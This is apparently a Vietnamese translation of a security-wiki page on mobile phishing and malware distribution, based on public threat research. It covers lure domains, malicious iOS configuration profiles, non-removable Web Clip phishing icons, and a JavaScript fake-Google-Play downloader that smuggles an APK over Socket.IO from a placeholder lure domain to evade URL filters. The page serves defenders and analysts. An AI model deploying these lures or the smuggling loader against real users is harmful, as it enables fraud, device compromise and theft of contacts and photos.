# <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Lừa đảo qua thiết bị di động & phát tán ứng dụng độc hại (Android & iOS)

{{#include ../../banners/hacktricks-training.md}}

> [!INFO]
> Trang này trình bày các kỹ thuật mà tác nhân đe dọa sử dụng để phát tán **tệp APK Android độc hại** và **cấu hình hồ sơ di động iOS** thông qua lừa đảo (SEO, kỹ nghệ xã hội, cửa hàng giả, ứng dụng hẹn hò, v.v.).
> Tài liệu này được biên soạn dựa trên chiến dịch SarangTrap do Zimperium zLabs phát hiện (2025) và các nghiên cứu công khai khác.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="attack-flow"></span>Luồng tấn công

1. **Cơ sở hạ tầng SEO/lừa đảo**
   * Đăng ký hàng chục tên miền nhái (hẹn hò, chia sẻ đám mây, dịch vụ xe hơi…).  
     – Dùng từ khóa và biểu tượng cảm xúc bằng ngôn ngữ địa phương trong phần tử `<title>` để có thứ hạng cao trên Google.  
     – Lưu trữ *cả* Android (`.apk`) lẫn hướng dẫn cài đặt iOS trên cùng một trang đích.
2. **Tải xuống giai đoạn đầu**
   * Android: liên kết trực tiếp đến APK *chưa ký* hoặc APK từ “cửa hàng bên thứ ba”.  
   * iOS: `itms-services://` hoặc liên kết HTTPS thông thường đến cấu hình hồ sơ **mobileconfig** độc hại (xem bên dưới).
3. **Hành vi sau cài đặt trên Android**
   * Việc thực thi có kiểm soát bởi C2, lạm dụng quyền, né tránh cơ chế của ứng dụng tải xuống, thu thập dữ liệu nền và các hành vi độc hại khác sau cài đặt được trình bày trong trang chuyên biệt về hậu khai thác mã độc Android bên dưới.
4. **Kỹ thuật phát tán trên iOS**
   * Một **cấu hình hồ sơ di động** có thể yêu cầu `PayloadType=com.apple.sharedlicenses`, `com.apple.managedConfiguration`, v.v. để đăng ký thiết bị vào chế độ giám sát kiểu “MDM”.  
   * Hướng dẫn kỹ nghệ xã hội:
     1. Mở Cài đặt ➜ *Đã tải về hồ sơ*.
     2. Chạm *Cài đặt* ba lần (có ảnh chụp màn hình trên trang lừa đảo).  
     3. Tin cậy hồ sơ chưa ký ➜ kẻ tấn công có được quyền truy cập *Danh bạ* và *Ảnh* mà không cần qua bước xét duyệt của App Store.
5. **Tải trọng Web Clip trên iOS (biểu tượng ứng dụng lừa đảo)**
   * Tải trọng `com.apple.webClip.managed` có thể **ghim URL lừa đảo lên Màn hình chính** cùng biểu tượng/nhãn mang thương hiệu.
   * Web Clip có thể chạy ở chế độ **toàn màn hình** (ẩn giao diện trình duyệt) và được đặt là **không thể xóa**, buộc nạn nhân phải xóa hồ sơ để gỡ biểu tượng.<sup>[[3]](#references)</sup>
6. **Lớp mạng**
   * HTTP thuần, thường dùng cổng 80 với tiêu đề HOST như `api.<phishingdomain>.com`.
   * `User-Agent: Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)` (không có TLS → dễ bị phát hiện).

## <span class="translation-source-anchor" id="android-malware-post-exploitation"></span>Mã độc Android sau khai thác

Để tìm hiểu về các chiến thuật mã độc Android sau khi cài đặt như C2, lạm dụng Trợ năng, lớp phủ, tự động hóa ATS, tải DEX theo từng giai đoạn, SMS tính phí cao và duy trì hiện diện, hãy xem:

{{#ref}}
../basic-forensic-methodology/android-malware-post-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="socketiowebsocket-based-apk-smuggling--fake-google-play-pages"></span>APK bị phát tán qua Socket.IO/WebSocket + trang Google Play giả mạo

Kẻ tấn công ngày càng thay thế các liên kết APK tĩnh bằng kênh Socket.IO/WebSocket được nhúng trong các trang dụ dỗ trông giống Google Play. Cách này che giấu URL tải mã độc, vượt qua bộ lọc URL/phần mở rộng và duy trì trải nghiệm cài đặt chân thực.<sup>[[2]](#references)[[4]](#references)</sup>

Luồng hoạt động điển hình của ứng dụng khách được ghi nhận trong thực tế:

<details>
<summary>Trình tải xuống Play giả mạo dùng Socket.IO (JavaScript)</summary>

```javascript
// Open Socket.IO channel and request payload
const socket = io("wss://<lure-domain>/ws", { transports: ["websocket"] });
socket.emit("startDownload", { app: "com.example.app" });

// Accumulate binary chunks and drive fake Play progress UI
const chunks = [];
socket.on("chunk", (chunk) => chunks.push(chunk));
socket.on("downloadProgress", (p) => updateProgressBar(p));

// Assemble APK client‑side and trigger browser save dialog
socket.on("downloadComplete", () => {
  const blob = new Blob(chunks, { type: "application/vnd.android.package-archive" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = "app.apk"; a.style.display = "none";
  document.body.appendChild(a); a.click();
});
```

</details>

Vì sao cách này né tránh được các biện pháp kiểm soát đơn giản:
- Không để lộ URL APK tĩnh; mã độc tải xuống được tái tạo trong bộ nhớ từ các khung WebSocket.
- Các bộ lọc URL/MIME/phần mở rộng chặn phản hồi .apk trực tiếp có thể bỏ sót dữ liệu nhị phân được truyền qua WebSocket/Socket.IO.
- Các trình thu thập dữ liệu và sandbox URL không thực thi WebSocket sẽ không tải được mã độc.

Xem thêm về chiến thuật và công cụ WebSocket:

{{#ref}}
../../pentesting-web/websocket-attacks.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Dark Side of Romance: Chiến dịch tống tiền SarangTrap](https://zimperium.com/blog/the-dark-side-of-romance-sarangtrap-extortion-campaign)
- [2] [Socket.IO](https://socket.io)
- [3] [Cài đặt tải mã Web Clips cho thiết bị Apple](https://support.apple.com/guide/deployment/web-clips-payload-settings-depbc7c7808/web)
- [4] [Trojan ngân hàng nhắm mục tiêu người dùng Android tại Indonesia và Việt Nam](https://dti.domaintools.com/banker-trojan-targeting-indonesian-and-vietnamese-android-users/)

{{#include ../../banners/hacktricks-training.md}}
